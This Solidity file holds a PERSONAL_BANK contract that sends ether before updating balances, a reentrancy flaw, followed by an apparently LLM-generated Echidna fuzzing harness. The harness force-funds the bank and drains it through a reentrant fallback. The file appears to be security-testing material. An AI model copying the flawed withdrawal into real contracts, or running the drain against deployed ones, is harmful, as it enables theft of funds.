pragma solidity ^0.4.19;
contract PERSONAL_BANK
{
    mapping (address=>uint256) public balances;   
    uint public MinSum = 1 ether;
    LogFile Log = LogFile(0x0486cF65A2F2F3A392CBEa398AFB7F5f0B72FF46);
    bool intitalized;
    function SetMinSum(uint _val)
    public
    {
        if(intitalized)revert();
        MinSum = _val;
    }
    function SetLogFile(address _log)
    public
    {
        if(intitalized)revert();
        Log = LogFile(_log);
    }
    function Initialized()
    public
    {
        intitalized = true;
    }
    function Deposit()
    public
    payable
    {
        balances[msg.sender]+= msg.value;
        Log.AddMessage(msg.sender,msg.value,"Put");
    }
    function Collect(uint _am)
    public
    payable
    {
        if(balances[msg.sender]>=MinSum && balances[msg.sender]>=_am)
        {
            if(msg.sender.call.value(_am)())
            {
                balances[msg.sender]-=_am;
                Log.AddMessage(msg.sender,_am,"Collect");
            }
        }
    }
    function() 
    public 
    payable
    {
        Deposit();
    }
}
contract LogFile
{
    struct Message
    {
        address Sender;
        string  Data;
        uint Val;
        uint  Time;
    }
    Message[] public History;
    Message LastMsg;
    function AddMessage(address _adr,uint _val,string _data)
    public
    {
        LastMsg.Sender = _adr;
        LastMsg.Time = now;
        LastMsg.Val = _val;
        LastMsg.Data = _data;
        History.push(LastMsg);
    }
}

// ===== AUTO-GENERATED ECHIDNA HARNESS (LLM) =====
pragma solidity ^0.4.19;

contract EchidnaHarness {
    PERSONAL_BANK public bank;
    uint256 public deposited;
    uint256 public withdrawn;

    constructor() public payable {
        bank = (new PERSONAL_BANK)(); // Deploy the bank
        selfdestructFund(address(bank), 2 ether); // Force-fund the bank with initial ETH
        bank.Initialized();
        bank.Deposit.value(1 ether)(); // Deposit 1 ether
        deposited = 1 ether;
    }

    function attack() public {
        bank.Collect(1 ether);
        assert(withdrawn <= deposited);
    }

    function() public payable {
        withdrawn += msg.value;
        if (address(bank).balance >= 1 ether) {
            bank.Collect(1 ether);
        }
    }

    function selfdestructFund(address target, uint256 amount) internal {
        SelfdestructHelper helper = (new SelfdestructHelper).value(amount)();
        helper.destroy(target);
    }
}

contract SelfdestructHelper {
    function SelfdestructHelper() public payable {}

    function destroy(address target) public {
        selfdestruct(target);
    }
}
